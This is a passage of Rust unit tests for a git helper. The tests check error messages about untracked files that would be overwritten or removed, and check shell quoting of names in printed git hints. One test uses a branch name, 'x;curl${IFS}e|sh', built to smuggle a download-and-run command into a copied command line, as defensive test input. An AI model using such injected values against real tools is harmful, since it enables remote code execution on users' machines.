            said.contains("would remove 1 untracked file") && said.contains("old/file"),
            "{said}"
        );
    }

    /// Bug this prevents: git refusing over files it would overwrite *and* files it would
    /// remove, said as the first kind alone, so moving those aside met the second refusal.
    /// Both kinds are named in one message.
    #[test]
    fn files_git_would_overwrite_and_remove_are_both_said() {
        let err = gitea_core::Error::new(gitea_core::error::ErrorKind::GitFailed {
            command: "git checkout x".to_owned(),
            stderr: "error: The following untracked working tree files would be overwritten by \
                     checkout:\n\tlocal.toml\nPlease move or remove them before you switch \
                     branches.\nerror: The following untracked working tree files would be \
                     removed by checkout:\n\told/file\nPlease move or remove them before you \
                     switch branches.\nAborting"
                .to_owned(),
            status: Some(1),
        });
        let said =
            in_the_way::<()>(&gitea_core::context::git::FakeGit::repo(), Err(err), "checkout")
                .unwrap_err()
                .to_string();
        assert!(said.contains("would overwrite 1 untracked or ignored file"), "{said}");
        assert!(said.contains("local.toml") && said.contains("old/file"), "{said}");
        assert!(said.contains("remove 1 untracked file"), "{said}");
    }

    /// Bug this prevents: a hint naming a branch, a remote or a path pasted into `git …` as typed,
    /// so a branch called `x;curl${IFS}e|sh` printed a command that runs a download when copied.
    /// Every word is quoted for a POSIX shell where it needs to be; a plain one is left bare.
    #[test]
    fn a_git_hint_quotes_every_name() {
        assert_eq!(git_hint(&["branch", "-D", "topic"]), "git branch -D topic");
        assert_eq!(
            git_hint(&["branch", "-D", "x;curl${IFS}e|sh"]),
            "git branch -D 'x;curl${IFS}e|sh'"
        );
        assert_eq!(git_hint(&["remote", "remove", "it's"]), r"git remote remove 'it'\''s'");
    }
}
